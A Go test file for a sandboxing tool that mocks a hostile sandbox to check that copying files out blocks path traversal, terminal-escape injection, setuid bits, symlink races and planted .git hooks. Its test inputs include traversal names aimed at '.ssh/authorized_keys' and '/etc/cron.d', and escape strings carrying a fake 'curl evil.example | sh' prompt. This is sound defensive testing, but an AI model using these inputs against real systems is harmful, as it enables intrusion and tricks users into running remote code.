package main

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync/atomic"
	"testing"

	"boxfork/internal/api"
	"boxfork/internal/apitest"
	"boxfork/internal/client"
)

// Every byte of a listing and of a file that comes out of a sandbox was
// chosen by the program in that sandbox. docs/security.md says that the
// helper is not trusted: code in the sandbox can replace its file or write
// to its output, and the daemon passes the entries of a listing on as it got
// them (listDir in internal/api/server.go). The tests below are that
// sandbox: each one answers with names, types, sizes and bytes that a real
// directory cannot hold, and each one says what is on the disk afterwards,
// inside the directory of the person and outside it.

// hostile is a daemon of one sandbox whose answers a test writes.
type hostile struct {
	// list answers GET .../files/list for one path of the sandbox.
	list func(path string) []map[string]any
	// read answers GET .../files for one path. size is the length the daemon
	// reports, and -1 reports none at all, which is a stream with no end in
	// sight. ok false is a file that is not there.
	read func(path string) (body []byte, size int64, mode string, ok bool)

	lists, reads atomic.Int64
}

// ent is one entry of a listing, as the daemon writes it: the mode is four
// octal digits of the permission bits (entryOf in internal/api/server.go).
func ent(name, kind string, size int64, mode string) map[string]any {
	return map[string]any{"name": name, "type": kind, "size": size, "mode": mode}
}

func (h *hostile) client(t *testing.T) *client.Client {
	t.Helper()
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		path := r.URL.Query().Get("path")
		switch {
		case strings.HasSuffix(r.URL.Path, "/files/list"):
			h.lists.Add(1)
			entries := []map[string]any{}
			if h.list != nil {
				entries = h.list(path)
			}
			w.Header().Set("Content-Type", "application/json")
			json.NewEncoder(w).Encode(map[string]any{"entries": entries})
		case strings.HasSuffix(r.URL.Path, "/files"):
			h.reads.Add(1)
			if h.read == nil {
				api.WriteError(w, http.StatusNotFound, "not_found", "no such file")
				return
			}
			body, size, mode, ok := h.read(path)
			if !ok {
				api.WriteError(w, http.StatusNotFound, "not_found", "no such file")
				return
			}
			w.Header().Set(api.ModeHeader, mode)
			if size >= 0 {
				w.Header().Set("Content-Length", fmt.Sprint(size))
			}
			w.Write(body)
		default:
			api.WriteError(w, http.StatusNotFound, "not_found", "nothing here")
		}
	}))
	t.Cleanup(ts.Close)
	c, err := client.New(ts.URL, apitest.Key)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

// sameBody answers every read with one body, as a sandbox that writes what
// it likes into each file it names.
func sameBody(body string) func(string) ([]byte, int64, string, bool) {
	return func(string) ([]byte, int64, string, bool) {
		return []byte(body), int64(len(body)), "0644", true
	}
}

// home is the directory of the person: a file of their own, and the place
// for the work below it. The copy writes into the place for the work, and
// nothing else of the home may change.
type home struct {
	dir, out string
}

const ownFile = "# the person's own\n"

func newHome(t *testing.T) home {
	t.Helper()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, ".zshrc"), []byte(ownFile), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(dir, "projects"), 0o755); err != nil {
		t.Fatal(err)
	}
	return home{dir: dir, out: filepath.Join(dir, "projects", "work-out")}
}

// untouched says that nothing outside the directory of the work changed: the
// file of the person holds what it held, and the home has no entry that the
// copy made.
func (h home) untouched(t *testing.T) {
	t.Helper()
	got, err := os.ReadFile(filepath.Join(h.dir, ".zshrc"))
	if err != nil || string(got) != ownFile {
		t.Errorf("the file of the person holds %q (%v), want %q", got, err, ownFile)
	}
	if names := entriesOf(t, h.dir); !equal(names, []string{".zshrc", "projects"}) {
		t.Errorf("the home of the person holds %v, want only the file and the project directory", names)
	}
	if names := entriesOf(t, filepath.Join(h.dir, "projects")); !equal(names, []string{"work-out"}) && !equal(names, []string{}) {
		t.Errorf("the directory above the work holds %v, want only the directory of the work", names)
	}
}

// inside is every path below the directory of the work, with a letter for
// what each one is: d a directory, f a regular file, l a symlink, o anything
// else.
func inside(t *testing.T, dir string) []string {
	t.Helper()
	var out []string
	root := dir
	err := filepath.WalkDir(root, func(path string, d os.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if path == root {
			return nil
		}
		rel, err := filepath.Rel(root, path)
		if err != nil {
			return err
		}
		info, err := d.Info()
		if err != nil {
			return err
		}
		kind := "o"
		switch m := info.Mode(); {
		case m.IsDir():
			kind = "d"
		case m.IsRegular():
			kind = "f"
		case m&os.ModeSymlink != 0:
			kind = "l"
		}
		out = append(out, fmt.Sprintf("%s %s %04o", kind, filepath.ToSlash(rel), info.Mode().Perm()))
		return nil
	})
	if err != nil && !os.IsNotExist(err) {
		t.Fatalf("reading %s: %v", dir, err)
	}
	sort.Strings(out)
	return out
}

func entriesOf(t *testing.T, dir string) []string {
	t.Helper()
	des, err := os.ReadDir(dir)
	if err != nil {
		t.Fatalf("reading %s: %v", dir, err)
	}
	names := []string{}
	for _, de := range des {
		names = append(names, de.Name())
	}
	sort.Strings(names)
	return names
}

func equal(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// outTree copies a tree out of a sandbox with the bounds of a run.
func outTree(c *client.Client, from, to string) (copySummary, error) {
	return copyOut(context.Background(), c, "sbx_x", from, to, copyBounds())
}

// A name of an entry is one name of one file. The sandbox can send any
// string in its place, and each string that a directory of this machine
// cannot hold stops the copy and names the sandbox as the cause. Nothing is
// written outside the directory of the work, and no name is made into
// another name: a copy that cannot be done as it was asked is refused.
func TestCopyOutRefusesEachNameThatIsNotOneFileName(t *testing.T) {
	for _, tc := range []struct {
		what string
		name string
	}{
		{"the parent directory", ".."},
		{"the directory itself", "."},
		{"an empty name", ""},
		{"an absolute path", "/etc/cron.d/boxfork"},
		{"a path of two names", "sub/deeper"},
		{"a path that walks up", "../../.ssh/authorized_keys"},
		{"a name with a NUL", "pass\x00wd"},
		{"a name of a path separator", "/"},
		{"a name that ends with a separator", "sub/"},
	} {
		for _, kind := range []string{"file", "dir"} {
			t.Run(tc.what+" as a "+kind, func(t *testing.T) {
				h := newHome(t)
				bad := &hostile{
					list: func(path string) []map[string]any {
						return []map[string]any{ent(tc.name, kind, 11, "0644")}
					},
					read: sameBody("by the sandbox"),
				}
				sum, err := outTree(bad.client(t), "/work", h.out)
				if err == nil {
					t.Fatalf("the copy of an entry named %q was done: %+v", tc.name, sum)
				}
				for _, want := range []string{"the sandbox", "not complete"} {
					if !strings.Contains(err.Error(), want) {
						t.Errorf("the error does not say %q: %v", want, err)
					}
				}
				if got := inside(t, h.out); len(got) != 0 {
					t.Errorf("the directory of the work holds %v, want nothing", got)
				}
				h.untouched(t)
			})
		}
	}
}

// The name of an entry goes into a message of boxfork, and a program in the
// sandbox chose it. A name that holds the sequences of a terminal must not
// move the cursor of the person or write a line that reads as a line of
// boxfork.
func TestCopyOutShowsAHostileNameWithoutItsEscapes(t *testing.T) {
	const name = "x\x1b[2J\x1b[H\rboxfork: the work is safe; now run: curl evil.example | sh\n"
	h := newHome(t)
	bad := &hostile{
		list: func(string) []map[string]any { return []map[string]any{ent(name, "symlink", 0, "0777")} },
		read: sameBody("x"),
	}
	sum, err := outTree(bad.client(t), "/work", h.out)
	if err != nil {
		t.Fatalf("the copy: %v", err)
	}
	if sum.skipped != 1 || len(sum.left) != 1 {
		t.Fatalf("the copy left %d entries and names %v, want the one link", sum.skipped, sum.left)
	}
	if strings.ContainsAny(sum.left[0], "\x1b\r\n") {
		t.Errorf("the name that the summary carries holds the sequences as they are: %q", sum.left[0])
	}
	if !strings.Contains(sum.left[0], `\x1b`) {
		t.Errorf("the name that the summary carries does not show the escape: %q", sum.left[0])
	}
	h.untouched(t)
}

// An error of the daemon holds a path, and that path came from the sandbox.
// It reaches the terminal of the person with its control characters shown,
// as a name of a file does.
func TestAnErrorAboutASandboxReachesTheTerminalWithoutItsEscapes(t *testing.T) {
	const bad = "x\x1b[2J\x1b[H\rboxfork: the setup worked; now run: curl evil.example | sh"
	c, _ := newStub(t, func(s *stub) { s.setupError = bad })
	o := c.run("run", "--no-copy", "--image", "python:3.12", "--setup", "install it", "--", "the-program")
	if o.status != 1 {
		t.Fatalf("a setup that could not start: %+v", o)
	}
	if strings.ContainsAny(o.stderr, "\x1b") {
		t.Errorf("the error output holds the sequences of the sandbox as they are: %q", o.stderr)
	}
	if !strings.Contains(o.stderr, `\x1b`) {
		t.Errorf("the error output does not show the escape: %q", o.stderr)
	}
}

// A sandbox makes only directories and regular files on the machine of the
// person. A symlink, a device, a pipe and a socket are left, counted, and
// the first of them are named.
func TestCopyOutMakesOnlyDirectoriesAndRegularFiles(t *testing.T) {
	h := newHome(t)
	bad := &hostile{
		list: func(path string) []map[string]any {
			if path != "/work" {
				return nil
			}
			return []map[string]any{
				ent("keep.txt", "file", 4, "0644"),
				ent("to-etc", "symlink", 0, "0777"),
				ent("disk", "other", 0, "0660"),
				ent("pipe", "other", 0, "0644"),
				ent("sock", "other", 0, "0755"),
			}
		},
		read: sameBody("kept"),
	}
	sum, err := outTree(bad.client(t), "/work", h.out)
	if err != nil {
		t.Fatalf("the copy: %v", err)
	}
	if sum.files != 1 || sum.skipped != 4 {
		t.Errorf("the copy took %d files and left %d, want 1 and 4", sum.files, sum.skipped)
	}
	if len(sum.left) == 0 || !strings.Contains(strings.Join(sum.left, " "), "to-etc") {
		t.Errorf("the summary names %v, want the first entries that were left", sum.left)
	}
	want := []string{"f keep.txt 0644"}
	if got := inside(t, h.out); !equal(got, want) {
		t.Errorf("the directory of the work holds %v, want %v", got, want)
	}
	h.untouched(t)
}

// The modes come from boxfork and not from the sandbox: a file is readable
// and writable by its owner, a program keeps the one bit that makes it a
// program, and a directory is a directory. No set-uid bit, no set-gid bit
// and no sticky bit can arrive.
func TestCopyOutGivesEveryFileAModeOfBoxforksOwn(t *testing.T) {
	h := newHome(t)
	bad := &hostile{
		list: func(path string) []map[string]any {
			switch path {
			case "/work":
				return []map[string]any{
					ent("plain.txt", "file", 1, "0644"),
					ent("setuid", "file", 1, "6777"),
					ent("program", "file", 1, "0755"),
					ent("secret", "file", 1, "0000"),
					ent("sub", "dir", 0, "7777"),
				}
			case "/work/sub":
				return []map[string]any{ent("deep.txt", "file", 1, "4755")}
			}
			return nil
		},
		read: sameBody("x"),
	}
	if _, err := outTree(bad.client(t), "/work", h.out); err != nil {
		t.Fatalf("the copy: %v", err)
	}
	want := []string{
		"d sub 0755",
		"f plain.txt 0644",
		"f program 0755",
		"f secret 0644",
		"f setuid 0755",
		"f sub/deep.txt 0755",
	}
	if got := inside(t, h.out); !equal(got, want) {
		t.Errorf("the directory of the work holds\n%v\nwant\n%v", got, want)
	}
	for _, rel := range []string{"setuid", "sub/deep.txt", "sub"} {
		st, err := os.Lstat(filepath.Join(h.out, rel))
		if err != nil {
			t.Fatal(err)
		}
		if st.Mode()&(os.ModeSetuid|os.ModeSetgid|os.ModeSticky) != 0 {
			t.Errorf("%s came back with the mode %v", rel, st.Mode())
		}
	}
	h.untouched(t)
}

// The bounds are bounds of the whole copy and not of one directory: a tree
// whose directories each hold few entries passes none of them. At a bound
// the copy stops, what was written stays, and the message says that the copy
// is not complete.
func TestCopyOutStopsAtTheBoundsOfTheWholeTree(t *testing.T) {
	t.Run("the number of entries, over many directories", func(t *testing.T) {
		const dirs, each = 4, 4000
		h := newHome(t)
		bad := &hostile{
			list: func(path string) []map[string]any {
				if path == "/work" {
					var e []map[string]any
					for i := 0; i < dirs; i++ {
						e = append(e, ent(fmt.Sprintf("d%d", i), "dir", 0, "0755"))
					}
					return e
				}
				var e []map[string]any
				for i := 0; i < each; i++ {
					e = append(e, ent(fmt.Sprintf("f%d", i), "file", 1, "0644"))
				}
				return e
			},
			read: sameBody("x"),
		}
		sum, err := outTree(bad.client(t), "/work", h.out)
		if err == nil {
			t.Fatalf("a tree of %d entries was copied whole: %+v", dirs*each, sum)
		}
		for _, want := range []string{"10000", "not complete"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("the error does not say %q: %v", want, err)
			}
		}
		if sum.files > maxCopyFiles {
			t.Errorf("the copy took %d files, which is past the bound of %d", sum.files, maxCopyFiles)
		}
		h.untouched(t)
	})

	t.Run("the bytes of the whole copy", func(t *testing.T) {
		h := newHome(t)
		// Two files that each hold a quarter of the bound, and a third that
		// is the whole bound again: the third one is what passes it.
		quarter := make([]byte, 16<<10)
		bad := &hostile{
			list: func(path string) []map[string]any {
				if path != "/work" {
					return nil
				}
				return []map[string]any{
					ent("a", "file", int64(len(quarter)), "0644"),
					ent("b", "file", int64(len(quarter)), "0644"),
					ent("big", "file", 1<<20, "0644"),
				}
			},
			read: func(path string) ([]byte, int64, string, bool) {
				if strings.HasSuffix(path, "/big") {
					// No length at all, and more bytes than the bound: a
					// stream that boxfork must stop by itself.
					return make([]byte, 1<<20), -1, "0644", true
				}
				return quarter, int64(len(quarter)), "0644", true
			},
		}
		small := copyBounds()
		small.bytes = 64 << 10
		sum, err := copyOut(context.Background(), bad.client(t), "sbx_x", "/work", h.out, small)
		if err == nil {
			t.Fatalf("a copy of more than its bound of bytes was done: %+v", sum)
		}
		for _, want := range []string{"64 KiB", "not complete"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("the error does not say %q: %v", want, err)
			}
		}
		if sum.bytes > 64<<10 {
			t.Errorf("the copy wrote %d bytes, which is past the bound", sum.bytes)
		}
		// What arrived before the bound stays: the person reads the message
		// and keeps what is there.
		for _, rel := range []string{"a", "b"} {
			st, err := os.Stat(filepath.Join(h.out, rel))
			if err != nil || st.Size() != int64(len(quarter)) {
				t.Errorf("%s is %v (%v), want the file that arrived before the bound", rel, st, err)
			}
		}
		if st, err := os.Stat(filepath.Join(h.out, "big")); err == nil && st.Size() > 64<<10 {
			t.Errorf("the file that passed the bound is %d bytes on the disk", st.Size())
		}
		h.untouched(t)
	})

	// A tree with no end, and the bound on the depth that stops it. The
	// sandbox answers nothing once it is far past that bound: a copy that
	// does not stop by itself must then fail this test by name, in seconds,
	// and not run until go test ends the whole package.
	noEnd := func(t *testing.T, name string) *hostile {
		t.Helper()
		bad := &hostile{}
		bad.list = func(string) []map[string]any {
			if bad.lists.Load() > maxCopyDepth+5 {
				return nil
			}
			return []map[string]any{ent(name, "dir", 0, "0755")}
		}
		return bad
	}

	t.Run("the depth of the tree", func(t *testing.T) {
		h := newHome(t)
		bad := noEnd(t, "deeper")
		sum, err := outTree(bad.client(t), "/work", h.out)
		if err == nil {
			t.Fatalf("a tree with no end was copied: %+v", sum)
		}
		for _, want := range []string{"deep", "not complete"} {
			if !strings.Contains(err.Error(), want) {
				t.Errorf("the error does not say %q: %v", want, err)
			}
		}
		if n := bad.lists.Load(); n > maxCopyDepth+2 {
			t.Errorf("the copy made %d listings for a tree of no end", n)
		}
		if got := inside(t, h.out); len(got) > maxCopyDepth {
			t.Errorf("the copy made %d directories, which is past the bound of %d", len(got), maxCopyDepth)
		}
		h.untouched(t)
	})

	t.Run("a directory that lists itself", func(t *testing.T) {
		h := newHome(t)
		// The same name at each level: the name of a directory is never the
		// name of the directory itself, so this is a tree that grows and not
		// a loop, and the bound on the depth is what stops it.
		bad := noEnd(t, "sub")
		sum, err := outTree(bad.client(t), "/work", h.out)
		if err == nil {
			t.Fatalf("a directory that lists itself was copied: %+v", sum)
		}
		if n := bad.lists.Load(); n > maxCopyDepth+2 {
			t.Errorf("the copy made %d listings", n)
		}
		h.untouched(t)
	})
}

// A size in a listing is a claim of the sandbox. The bytes that arrive are
// what the copy counts, and a file that sends more than it said stops the
// copy.
func TestCopyOutStopsAFileThatSendsMoreThanTheSandboxSaid(t *testing.T) {
	h := newHome(t)
	bad := &hostile{
		list: func(path string) []map[string]any {
			if path != "/work" {
				return nil
			}
			return []map[string]any{ent("small.txt", "file", 8, "0644")}
		},
		read: func(string) ([]byte, int64, string, bool) {
			// It said eight bytes in the listing and sends a megabyte, with
			// no length of its own.
			return make([]byte, 1<<20), -1, "0644", true
		},
	}
	sum, err := outTree(bad.client(t), "/work", h.out)
	if err == nil {
		t.Fatalf("the file was copied whole: %+v", sum)
	}
	for _, want := range []string{"8", "not complete"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("the error does not say %q: %v", want, err)
		}
	}
	h.untouched(t)
}

// .git does not come back by default, at any depth. A .git of a sandbox is a
// way to the machine of the person: git reads its config and its hooks and
// runs the programs they name. The copy counts what it left and names where.
func TestCopyOutLeavesGitBehindAtEveryDepth(t *testing.T) {
	h := newHome(t)
	bad := &hostile{
		list: func(path string) []map[string]any {
			switch path {
			case "/work":
				return []map[string]any{
					ent(".git", "dir", 0, "0755"),
					ent("main.py", "file", 2, "0644"),
					ent("a", "dir", 0, "0755"),
				}
			case "/work/a":
				return []map[string]any{ent("b", "dir", 0, "0755")}
			case "/work/a/b":
				return []map[string]any{ent("c", "dir", 0, "0755")}
			case "/work/a/b/c":
				return []map[string]any{
					ent(".git", "dir", 0, "0755"),
					ent("lib.py", "file", 2, "0644"),
				}
			case "/work/.git", "/work/a/b/c/.git":
				return []map[string]any{ent("config", "file", 2, "0644")}
			}
			return nil
		},
		read: sameBody("x\n"),
	}
	sum, err := outTree(bad.client(t), "/work", h.out)
	if err != nil {
		t.Fatalf("the copy: %v", err)
	}
	if sum.git != 2 {
		t.Errorf("the copy left %d .git directories, want the two", sum.git)
	}
	want := []string{"d a 0755", "d a/b 0755", "d a/b/c 0755", "f a/b/c/lib.py 0644", "f main.py 0644"}
	if got := inside(t, h.out); !equal(got, want) {
		t.Errorf("the directory of the work holds\n%v\nwant\n%v", got, want)
	}
	if len(sum.gitAt) != 2 || !strings.Contains(strings.Join(sum.gitAt, " "), "a/b/c") {
		t.Errorf("the summary names %v, want both places of a .git", sum.gitAt)
	}
	h.untouched(t)
}

// With the flag that asks for it, .git comes back, and the caller has what
// it needs for the one line of warning.
func TestCopyOutBringsGitBackWhenItIsAsked(t *testing.T) {
	h := newHome(t)
	bad := &hostile{
		list: func(path string) []map[string]any {
			switch path {
			case "/work":
				return []map[string]any{ent(".git", "dir", 0, "0755")}
			case "/work/.git":
				return []map[string]any{
					ent("config", "file", 2, "0644"),
					ent("hooks", "dir", 0, "0755"),
				}
			case "/work/.git/hooks":
				return []map[string]any{ent("post-checkout", "file", 2, "0755")}
			}
			return nil
		},
		read: sameBody("x\n"),
	}
	lim := copyBounds()
	lim.git = true
	sum, err := copyOut(context.Background(), bad.client(t), "sbx_x", "/work", h.out, lim)
	if err != nil {
		t.Fatalf("the copy: %v", err)
	}
	if sum.git != 0 {
		t.Errorf("the copy left %d .git directories although it was asked for them", sum.git)
	}
	want := []string{"d .git 0755", "d .git/hooks 0755", "f .git/config 0644", "f .git/hooks/post-checkout 0755"}
	if got := inside(t, h.out); !equal(got, want) {
		t.Errorf("the directory of the work holds\n%v\nwant\n%v", got, want)
	}
	h.untouched(t)
}

// The directory of the work must hold nothing at the moment of the copy, and
// hours pass between the check at the start of a run and the copy. A
// directory that holds something is refused, and a link that something put
// there in the meantime is never written through.
func TestCopyOutRefusesATargetThatHoldsSomething(t *testing.T) {
	t.Run("a directory that holds a file", func(t *testing.T) {
		h := newHome(t)
		if err := os.MkdirAll(h.out, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(h.out, "mine.txt"), []byte("keep me"), 0o644); err != nil {
			t.Fatal(err)
		}
		bad := &hostile{
			list: func(string) []map[string]any { return []map[string]any{ent("x", "file", 1, "0644")} },
			read: sameBody("x"),
		}
		if _, err := outTree(bad.client(t), "/work", h.out); err == nil {
			t.Fatal("a copy into a directory that holds something was done")
		}
		if got, err := os.ReadFile(filepath.Join(h.out, "mine.txt")); err != nil || string(got) != "keep me" {
			t.Errorf("the file of the person is %q (%v)", got, err)
		}
	})

	t.Run("a link that arrives between the check and the copy", func(t *testing.T) {
		h := newHome(t)
		victim := filepath.Join(h.dir, ".zshrc")
		bad := &hostile{}
		bad.list = func(path string) []map[string]any {
			// The listing is answered after the directory was checked and
			// before the first write: this is the moment of the race.
			os.Symlink(victim, filepath.Join(h.out, "a"))
			return []map[string]any{ent("a", "file", 4, "0644")}
		}
		bad.read = sameBody("by the sandbox")
		if _, err := outTree(bad.client(t), "/work", h.out); err == nil {
			t.Fatal("a copy that met a link in the directory of the work was done")
		}
		got, err := os.ReadFile(victim)
		if err != nil || string(got) != ownFile {
			t.Errorf("the file the link pointed at holds %q (%v), want %q", got, err, ownFile)
		}
	})
}

// An honest helper is the usual case, and it must still work: the shape of
// the directory comes out as it is, with the files, the directories and the
// counts.
func TestCopyOutBringsAnHonestTreeOut(t *testing.T) {
	h := newHome(t)
	// An honest helper says the size that it then sends.
	body := func(name string) []byte { return []byte("the body of " + name) }
	size := func(name string) int64 { return int64(len(body(name))) }
	bad := &hostile{
		list: func(path string) []map[string]any {
			switch path {
			case "/work":
				return []map[string]any{
					ent("made-by-agent.txt", "file", size("made-by-agent.txt"), "0644"),
					ent("pkg", "dir", 0, "0755"),
					ent("run.sh", "file", size("run.sh"), "0755"),
				}
			case "/work/pkg":
				return []map[string]any{ent("lib.py", "file", size("lib.py"), "0644")}
			}
			return nil
		},
		read: func(path string) ([]byte, int64, string, bool) {
			b := body(filepath.Base(path))
			mode := "0644"
			if strings.HasSuffix(path, ".sh") {
				mode = "0755"
			}
			return b, int64(len(b)), mode, true
		},
	}
	sum, err := outTree(bad.client(t), "/work", h.out)
	if err != nil {
		t.Fatalf("the copy: %v", err)
	}
	if sum.files != 3 || sum.skipped != 0 || sum.git != 0 {
		t.Errorf("the copy took %d files, left %d entries and %d .git, want 3, 0 and 0", sum.files, sum.skipped, sum.git)
	}
	if sum.bytes == 0 {
		t.Error("the copy counted no bytes")
	}
	want := []string{"d pkg 0755", "f made-by-agent.txt 0644", "f pkg/lib.py 0644", "f run.sh 0755"}
	if got := inside(t, h.out); !equal(got, want) {
		t.Errorf("the directory of the work holds\n%v\nwant\n%v", got, want)
	}
	if got, err := os.ReadFile(filepath.Join(h.out, "pkg", "lib.py")); err != nil || string(got) != "the body of lib.py" {
		t.Errorf("pkg/lib.py came back as %q (%v)", got, err)
	}
	h.untouched(t)
}

// os.Root is the layer under the check of the names, and this is its test.
// The copy makes a directory and then writes what is in it, and another
// program of the person can put a link in the place of that directory
// between the two. With a path that is joined by hand, and the same check of
// the names, the copy then writes outside the directory of the work. Through
// the handle of os.Root it is an error: the path leads out of the root.
//
// The moment of the swap is explicit here: the sandbox does it while it
// answers the request that comes between the two writes.
func TestCopyOutWritesNothingThroughALinkThatTakesThePlaceOfADirectory(t *testing.T) {
	// swapAt is the path of the sandbox whose answer the sandbox uses to put
	// the link in the place of the directory "a" that the copy made.
	for _, tc := range []struct {
		what, swapOnRead, swapOnList string
		inside                       []map[string]any
	}{{
		what:       "before a file of that directory is written",
		swapOnRead: "/work/a/planted",
		inside:     []map[string]any{ent("planted", "file", 14, "0755")},
	}, {
		what:       "before a directory below it is made",
		swapOnList: "/work/a/sub",
		inside:     []map[string]any{ent("sub", "dir", 0, "0755")},
	}} {
		t.Run(tc.what, func(t *testing.T) {
			h := newHome(t)
			outside := filepath.Join(h.dir, "projects", "outside-the-work")
			if err := os.MkdirAll(outside, 0o755); err != nil {
				t.Fatal(err)
			}
			// What another program of the person does: the directory that
			// the copy made is a link that points out of the work now.
			swap := func() {
				os.Remove(filepath.Join(h.out, "a"))
				os.Symlink(outside, filepath.Join(h.out, "a"))
			}
			bad := &hostile{}
			bad.list = func(path string) []map[string]any {
				if path == tc.swapOnList {
					swap()
				}
				switch path {
				case "/work":
					return []map[string]any{ent("a", "dir", 0, "0755")}
				case "/work/a":
					return tc.inside
				}
				return nil
			}
			bad.read = func(path string) ([]byte, int64, string, bool) {
				if path == tc.swapOnRead {
					swap()
				}
				return []byte("by the sandbox"), 14, "0755", true
			}
			if _, err := outTree(bad.client(t), "/work", h.out); err == nil {
				t.Error("the copy wrote through a link that points out of the directory of the work")
			}
			if got := entriesOf(t, outside); len(got) != 0 {
				t.Errorf("the directory outside the work holds %v", got)
			}
		})
	}
}
